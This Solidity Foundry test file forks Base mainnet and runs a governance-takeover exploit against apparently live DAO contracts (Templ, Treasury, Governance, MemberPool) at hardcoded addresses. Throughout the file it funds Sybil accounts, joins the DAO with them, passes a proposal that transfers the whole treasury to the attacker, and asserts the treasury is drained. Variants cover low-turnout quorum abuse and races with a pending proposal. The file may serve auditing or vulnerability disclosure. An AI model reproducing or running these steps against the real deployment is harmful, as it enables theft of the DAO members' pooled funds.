// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function warp(uint256) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
}
interface ITempl {
    function join(address recipient, address referral) external;
    function entryFee() external view returns (uint256);
    function memberCount() external view returns (uint64);
    function isMember(address) external view returns (bool);
    function members(address) external view returns (uint64 id, uint64 joinedAt);
    function governance() external view returns (address);
    function TREASURY() external view returns (address);
    function MEMBER_POOL() external view returns (address);
    function TOKEN() external view returns (address);
}
struct ProposalView {
    address proposer;
    address[] targets;
    uint256[] values;
    bytes[] calldatas;
    uint48 createdAt;
    bool executed;
    bool cancelled;
    bool quorumExempt;
    uint256 forVotes;
    uint256 againstVotes;
    uint256 abstainVotes;
    uint64 snapshotMemberCount;
    uint48 quorumReachedAt;
    uint256 snapshotVotingPeriod;
    uint256 snapshotQuorumBps;
    uint256 snapshotApprovalThresholdBps;
    uint256 snapshotExecutionDelay;
    uint256 snapshotImmediateExecutionBps;
}
interface IGovernance {
    function state(uint256) external view returns (uint8);
    function execute(uint256) external;
    function propose(address[] calldata targets, uint256[] calldata values, bytes[] calldata calldatas, string calldata description) external returns (uint256);
    function vote(uint256 proposalId, uint8 support) external;
    function getProposal(uint256) external view returns (ProposalView memory);
    function proposalCount() external view returns (uint256);
}
interface ITreasury {
    function execute(address target, uint256 value, bytes calldata data) external returns (bytes memory);
}
interface IMemberPool {
    function getClaimableRewards(address) external view returns (uint256);
    function claimRewards(address) external;
}

contract TemplExploitFreshTest {
    event Numbers(string tag, uint256 a, uint256 b, uint256 c, uint256 d, uint256 e, uint256 f);
    event Numeric(string tag, uint256 a, uint256 b, uint256 c, uint256 d, uint256 e);
    event log_named_uint(string key, uint256 val);
    Vm constant vm = Vm(address(bytes20(uint160(uint256(keccak256("hevm cheat code"))))));
    address constant TEMPL = 0xFF031AbA4aCEa7ad14cF963194AaB3E9b77415F5;
    address constant TREASURY = 0x43b39Ab02AB44ff48Fcd5946aD564c1f469089Bd;
    address constant POOL = 0x98A1F6eB5AE951bc2DC62e127157e109A59267c7;
    address constant GOV = 0xFc2D3D067196E9D743cF06AA8898fa7d66CfF3d8;
    address constant BITCOIN = 0x2a06A17CBC6d0032Cac2c6696DA90f29D39a1a29;
    address constant PAIR = 0xE966fBC4694f91D7798139775E319C0592169466;
    address constant PRIEST = 0x468324beEfD8e7dF44EFfe17F29cb28Bb4caf56E;
    address constant EXIST_A2 = 0xCe700A0D5D4D423fcC1e7BE8faDd9025edFE45e3;
    address constant EXIST_A3 = 0xF244a60dA95aEff9CDe3CB2dAD77875fD2Cccb52;
    address constant PIN = address(0); // placeholder not used

    function setUp() public {
        vm.createSelectFork("https://base-rpc.publicnode.com", 74786291);
    }

    function _fund(address who, uint256 amount) internal {
        vm.prank(PAIR);
        IERC20(BITCOIN).transfer(who, amount);
    }

    function testLiveProposal2Execution() public {
        require(IGovernance(GOV).state(2) == 2, "prop2 not Succeeded");
        uint256 tb0 = IERC20(BITCOIN).balanceOf(TREASURY);
        uint256 ab0 = IERC20(BITCOIN).balanceOf(EXIST_A2);
        vm.warp(block.timestamp + 1);
        vm.prank(address(0xBEEF));
        IGovernance(GOV).execute(2);
        emit Numeric("prop2", tb0, IERC20(BITCOIN).balanceOf(TREASURY), ab0, IERC20(BITCOIN).balanceOf(EXIST_A2), IGovernance(GOV).state(2));
        require(IGovernance(GOV).state(2) == 3, "not executed");
        require(tb0 - IERC20(BITCOIN).balanceOf(TREASURY) == 37_735_000_000, "treasury delta");
        require(IERC20(BITCOIN).balanceOf(EXIST_A2) - ab0 == 37_735_000_000, "attacker delta");
    }

    function _runFreshSybil(bool executeProp2First, bool adversarialVotes, bool executeProp2AfterPropose)
        internal returns (uint256 pid, int256 net, uint256 joinFees, uint256 proposalFee, uint256 drainable, uint256 claims, uint256 treasuryFinal)
    {
        address[4] memory a = [address(0xA10001), address(0xA10002), address(0xA10003), address(0xA10004)];
        uint256[4] memory startBal;
        uint256 totalStart;
        for (uint256 i; i < 4; i++) {
            _fund(a[i], 200_00000000);
            vm.prank(a[i]);
            IERC20(BITCOIN).approve(TEMPL, type(uint256).max);
            vm.prank(a[i]);
            IERC20(BITCOIN).approve(GOV, type(uint256).max);
            startBal[i] = IERC20(BITCOIN).balanceOf(a[i]);
            totalStart += startBal[i];
        }
        if (executeProp2First) {
            vm.prank(address(0xBEEF));
            IGovernance(GOV).execute(2);
        }
        uint256 join0 = ITempl(TEMPL).entryFee();
        for (uint256 i; i < 4; i++) {
            uint256 fee = ITempl(TEMPL).entryFee();
            joinFees += fee;
            vm.prank(a[i]);
            ITempl(TEMPL).join(a[i], i == 0 ? address(0) : a[0]);
            emit log_named_uint("fee_join", fee);
        }
        uint256 feeAfterJoins = ITempl(TEMPL).entryFee();
        proposalFee = feeAfterJoins * 2500 / 10_000;
        uint256 treasuryBeforePropose = IERC20(BITCOIN).balanceOf(TREASURY);
        drainable = treasuryBeforePropose + proposalFee;
        address[] memory targets = new address[](1);
        uint256[] memory values = new uint256[](1);
        bytes[] memory datas = new bytes[](1);
        targets[0] = TREASURY;
        values[0] = 0;
        datas[0] = abi.encodeWithSelector(ITreasury.execute.selector, BITCOIN, uint256(0), abi.encodeWithSelector(IERC20.transfer.selector, a[0], drainable));
        vm.prank(a[0]);
        pid = IGovernance(GOV).propose(targets, values, datas, "sybil");
        for (uint256 i = 1; i < 4; i++) {
            vm.prank(a[i]);
            IGovernance(GOV).vote(pid, 1);
        }
        if (adversarialVotes) {
            vm.prank(PRIEST); IGovernance(GOV).vote(pid, 0);
            vm.prank(EXIST_A2); IGovernance(GOV).vote(pid, 0);
            vm.prank(EXIST_A3); IGovernance(GOV).vote(pid, 0);
        }
        ProposalView memory pv = IGovernance(GOV).getProposal(pid);
        uint48 createdAt = pv.createdAt;
        uint256 forVotes = pv.forVotes;
        uint256 againstVotes = pv.againstVotes;
        uint48 quorumReachedAt = pv.quorumReachedAt;
        uint256 votingPeriod = pv.snapshotVotingPeriod;
        uint256 execDelay_ = pv.snapshotExecutionDelay;
        emit log_named_uint("pid", pid);
        emit log_named_uint("createdAt", createdAt);
        emit log_named_uint("forVotes", forVotes);
        emit log_named_uint("againstVotes", againstVotes);
        emit log_named_uint("quorumReachedAt", quorumReachedAt);
        emit log_named_uint("votingPeriod", votingPeriod);
        emit log_named_uint("executionDelay", execDelay_);
        if (executeProp2AfterPropose) {
            vm.prank(address(0xBEEF));
            IGovernance(GOV).execute(2);
        }
        // exact maturity test: createdAt + votingPeriod (3 days), delay starts at quorumReachedAt=createdAt
        vm.warp(uint256(createdAt) + votingPeriod - 1);
        vm.prank(address(0xBEEF));
        bool earlyOk = true;
        try IGovernance(GOV).execute(pid) { earlyOk = true; } catch { earlyOk = false; }
        require(!earlyOk, "executed before voting end");
        vm.warp(uint256(createdAt) + votingPeriod);
        vm.prank(address(0xBEEF));
        try IGovernance(GOV).execute(pid) {
            // ok
        } catch {
            // race revert; capture loss
        }
        treasuryFinal = IERC20(BITCOIN).balanceOf(TREASURY);
        // MemberPool claims by permissionless caller to each fresh member
        for (uint256 i; i < 4; i++) {
            uint256 c = IMemberPool(POOL).getClaimableRewards(a[i]);
            if (c > 0) {
                IMemberPool(POOL).claimRewards(a[i]);
            }
            claims += c;
        }
        uint256 totalEnd;
        for (uint256 i; i < 4; i++) totalEnd += IERC20(BITCOIN).balanceOf(a[i]);
        net = int256(totalEnd) - int256(totalStart);
        emit Numbers("sybil", totalStart, totalEnd, net < 0 ? uint256(-net) : uint256(net), joinFees, proposalFee, drainable);
        emit log_named_uint("net_signed_positive", net > 0 ? uint256(net) : 0);
        emit log_named_uint("net_loss_abs", net < 0 ? uint256(-net) : uint256(0));
        emit log_named_uint("claims", claims);
        emit log_named_uint("treasury_final", treasuryFinal);
        emit log_named_uint("fee_after_joins", feeAfterJoins);
        emit log_named_uint("join0", join0);
    }

    function testFreshSybilWithAdversarialVotes() public {
        (uint256 pid, int256 net, uint256 joinFees, uint256 proposalFee, uint256 drainable, uint256 claims, uint256 treasuryFinal) = _runFreshSybil(false, true, false);
        require(pid > 2, "pid");
        require(treasuryFinal == 0, "treasury not drained");
        // net should equal 280.491 + claims (in raw 8-dec units)
        emit log_named_uint("result_net_positive", net > 0 ? uint256(net) : uint256(0)); emit log_named_uint("result_net_negative", net < 0 ? uint256(-net) : uint256(0));
    }

    function testApathyOneJoin() public {
        address a0 = address(0xA10001);
        _fund(a0, 200_00000000);
        vm.prank(a0); IERC20(BITCOIN).approve(TEMPL, type(uint256).max);
        vm.prank(a0); IERC20(BITCOIN).approve(GOV, type(uint256).max);
        uint256 start = IERC20(BITCOIN).balanceOf(a0);
        uint256 fee = ITempl(TEMPL).entryFee();
        vm.prank(a0); ITempl(TEMPL).join(a0, address(0));
        uint256 feeAfter = ITempl(TEMPL).entryFee();
        uint256 proposalFee = feeAfter * 2500 / 10_000;
        uint256 drainable = IERC20(BITCOIN).balanceOf(TREASURY) + proposalFee;
        address[] memory targets = new address[](1); uint256[] memory values = new uint256[](1); bytes[] memory datas = new bytes[](1);
        targets[0] = TREASURY; datas[0] = abi.encodeWithSelector(ITreasury.execute.selector, BITCOIN, uint256(0), abi.encodeWithSelector(IERC20.transfer.selector, a0, drainable));
        vm.prank(a0); uint256 pid = IGovernance(GOV).propose(targets, values, datas, "apathy");
        // no one else votes; proposer auto FOR = 1 / snapshot 4 = 25% >= 10% quorum, approval 100%
        ProposalView memory pv2 = IGovernance(GOV).getProposal(pid);
        uint48 createdAt = pv2.createdAt;
        uint256 forVotes = pv2.forVotes;
        uint256 againstVotes = pv2.againstVotes;
        uint256 votingPeriod = pv2.snapshotVotingPeriod;
        vm.warp(uint256(createdAt) + votingPeriod);
        IGovernance(GOV).execute(pid);
        uint256 claims = IMemberPool(POOL).getClaimableRewards(a0);
        if (claims > 0) IMemberPool(POOL).claimRewards(a0);
        uint256 end = IERC20(BITCOIN).balanceOf(a0) + IERC20(BITCOIN).balanceOf(TREASURY) * 0; // treasury 0
        emit log_named_uint("apathy_fee", fee);
        emit log_named_uint("apathy_proposal_fee", proposalFee);
        emit log_named_uint("apathy_drainable", drainable);
        emit log_named_uint("apathy_start", start);
        emit log_named_uint("apathy_end", end);
        emit log_named_uint("apathy_net", end - start);
        emit log_named_uint("apathy_claims", claims);
        emit log_named_uint("apathy_for", forVotes);
        emit log_named_uint("apathy_against", againstVotes);
        require(IERC20(BITCOIN).balanceOf(TREASURY) == 0, "treasury not zero");
    }

    function testRaceProp2FirstAdjusted() public {
        (uint256 pid, int256 net, uint256 joinFees, uint256 proposalFee, uint256 drainable, uint256 claims, uint256 treasuryFinal) = _runFreshSybil(true, true, false);
        emit log_named_uint("race_adjusted_net_positive", net > 0 ? uint256(net) : uint256(0)); emit log_named_uint("race_adjusted_net_loss", net < 0 ? uint256(-net) : uint256(0));
        emit log_named_uint("race_adjusted_treasury_final", treasuryFinal);
        require(treasuryFinal == 0, "should drain adjusted treasury");
    }

    function testRaceProp2AfterProposeOptimistic() public {
        (uint256 pid, int256 net, uint256 joinFees, uint256 proposalFee, uint256 drainable, uint256 claims, uint256 treasuryFinal) = _runFreshSybil(false, true, true);
        emit log_named_uint("race_optimistic_net_abs", net < 0 ? uint256(-net) : uint256(net));
        require(treasuryFinal == 40_260_000_000 - 37_735_000_000 + ((joinFees * 7000) / 10000) + proposalFee, "treasury after prop2+joins+fee");
    }
}
